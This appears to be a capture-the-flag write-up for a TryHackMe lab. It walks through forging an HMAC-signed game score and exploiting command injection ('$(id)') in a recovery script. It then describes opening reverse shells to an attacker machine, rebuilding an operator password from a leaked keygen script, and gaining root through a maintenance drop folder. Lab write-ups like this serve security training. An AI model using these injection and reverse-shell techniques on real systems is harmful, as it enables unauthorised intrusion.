# SQ1 - The Unwinnable Game

```js
SCORE_SECRET = "yeti-loves-round-numbers"
WIN_SCORE = 50
ACHIEVED_SCORE = <<user achieved score>>

this is then submitted for review through the API:

hmacSha256Hex(SCORE_SECRET, String(ACHIEVED_SCORE))
```

it seems we can forge the score, using the JS config and console to compute the needed check value. Yeti loves round numbers, so we will try all round numbers manually until it starts to bother me.

hmacSha256Hex("yeti-loves-round-numbers", String(4))
"b8623f8cdfc99d3cae8b46c38eda8a415ae6b9878996e91718970a66eaa2d39d"

hmacSha256Hex("yeti-loves-round-numbers", String(6))
"8e9a35818957d70dc0597b0cb435f533eaebdd73619e4cd1b1e4b9d0a6d03e48"
​
hmacSha256Hex("yeti-loves-round-numbers", String(10))
"d34fc97b1f1929bdd2542149e67dfbbf0f11080083b90bfb6c15f9ff3754581b" 

hmacSha256Hex("yeti-loves-round-numbers", String(100))
"ec8425c96f613570d7bdc5c513c6e579ee707a187adaf7826c33f237dbebccc9" 

yep we got in with 100

we can now use yeti's file recovery, allowing us to input the name for who we want to recover.

we are of course cheeky breeki and immediately try a few forms of injection

`$(id)` seems to work $(id)

[recover] searching the Cypher Stream for 'uid=1001(relay)'...
[recover] no bundle for 'uid=1001(relay)' in the stream.
[recover] check the household name and try again.

congrats, you played yourself Yeti...

so now how do we get back at him 

we tried a few revshells and nc mkfifo worked [revshells.com](www.revshells.com)

we are "relay"


`/opt/cypher-stream/recover.sh` - this is the recovery script


we find his history, specifically this part:

```
cd /opt
    7  ls -al
    8  cd cypher-stream
    9  ls -al
   10  python3 keygen.py
   11  cat flag_enum.txt
   12  cat keygen.py
   13  python3 keygen.py
   14  su operator
   15  exit
```

to better work with this machine we have to upgrade to full shell with import pty, ..., crtl + z, stty raw -echo;fg


we inspect the encrypting script and it is laughably simple:

note: "$1" is the argument passed as the file to recover (with zero restriction - that's how we got a reverse shell)

```
name="$1"
queue="/opt/cypher-stream/queue"
enc="${queue}/${name}.enc"
...
# nothing else, just says the file is recovered even though nothing was decrypted or moved anywhere...
```

we also found a script which root uses to regenerate an operators password

```python
# Regenerates the operator maintenance account's password
import hashlib
import socket

ROTATION_SALT = "ransommit-cypher-2026"


def operator_password() -> str:
    hostname = socket.gethostname()
    digest = hashlib.sha256((hostname + ROTATION_SALT).encode()).hexdigest()
    return digest[:16]


if __name__ == "__main__":
    print(operator_password())
```

i ran this somewhere online and got this:

88986b5ea2e6d9c5

with this i ran `su operator` and got in

operator@tryhackme-2404:~$ `cat README`
Operator,

You don't get sudo. You know why. Whatever needs doing that requires
root, a restart, a cleanup, a config reload, drop it in maintenance/
and it gets picked up and actioned within a few seconds.

Don't make me regret this.

(Y.)


you are going to regret this...


we put a basic revshell (bash -i from revshells.com) to attacker machine there and root connected back. 

note: It was impossible for me to capture how root processes it or try to catch it on the compromised machine.